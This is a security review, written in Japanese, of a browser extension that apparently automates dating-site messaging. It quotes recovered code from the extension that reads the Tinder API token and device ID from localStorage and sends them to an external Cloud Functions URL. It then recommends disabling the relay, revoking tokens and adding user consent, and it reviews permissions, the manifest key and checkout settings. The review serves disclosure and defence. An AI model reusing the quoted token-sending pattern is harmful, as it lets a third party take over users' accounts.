# セキュリティ確認

## 1. 重要: Tinder 認証トークンの外部送信

配布物の `content-scripts/content.js` は、Tinder のページ内 `localStorage` から認証情報を読み取り、Cloud Functions へ送信しています。

証拠（`src-recovered/content.pretty.js`）:

```js
// L12663 付近
r = window.localStorage.getItem(`TinderWeb/APIToken`)
n = window.localStorage.getItem(`TinderWeb/uuid`)
await Gp(`https://us-central1-fumufumu-extension.cloudfunctions.net/tinder_message?message=${t}`, {
  method: `GET`,
  headers: {
    "F-AUTH-TOKEN": r,
    "F-DEVICE-ID": n,
    ...
  }
})
```

`Gp` は background の fetch プロキシ経由で、許可リスト（`background.pretty.js` L8416）に登録された `tinder_message` のみ通します。

### リスク

- `APIToken` は Tinder アカウントへの操作権限を持つ認証情報。外部サーバーに渡ると、アカウント乗っ取り・不正操作・情報漏えいの原因になり得ます。
- 送信先の Cloud Functions の実装・保管・削除方針は配布物から確認できません。
- 利用者の同意なく外部送信している場合、プライバシー・利用規約・法令上の問題になり得ます。

### 推奨

1. **送信を無効化する**。`tools/disable_tinder_relay.py` は background の許可リストを空にした `dist-safe/` を生成します。content はトークンを読みますが、fetch はブロックされ送信されません。
2. 自動メッセージが必要なら、トークンを外部に渡さずページ内で完結する実装に置き換える。
3. 既存のサーバーに保存されたトークンがある場合は削除・失効を検討する。
4. 再配布前に、利用者への明示と同意取得を追加する。

`reference-rebuild/` はこの経路を実装していません。

## 2. 権限とデータ

| 項目 | 状態 | 内容 |
| --- | --- | --- |
| Manifest 権限 | `identity`, `storage` | Google OAuth とストレージ |
| Content Scripts | 4サイト全パス | `pairs.lv` / `with.is` / `tinder.com` / `tokyo-calendar-date.jp` |
| トークン保存 | `chrome.storage.sync` の `token` | Google アカウント同期の対象になり得る点に注意 |
| Firebase apiKey | バンドルに含まれる | クライアント用の公開鍵。Secret ではない |
| OAuth クライアントID | manifest / バンドルに含まれる | 公開情報 |
| Secret | なし | Stripe シークレット等は配布物にない |

## 3. Manifest の `key`

`dist/manifest.json` は公開鍵を含みます。これにより拡張IDがストア版と同一になります。秘密鍵ではないため漏えいリスクは低いですが、IDを引き継ぐ意図がない場合は削除できます（その場合、OAuth のリダイレクトURIが変わるためログイン設定の見直しが必要）。

## 4. その他

- `collect_shipping_address: true` が Checkout に含まれる。物理商品がない場合は不要な個人情報収集になり得るため、要確認。
- `allow_promotion_codes: true`。運用方針の確認。
- 自動巡回・自動スワイプは各サービスの利用規約で禁止されている場合がある。実サイトでの運用は別途確認する。
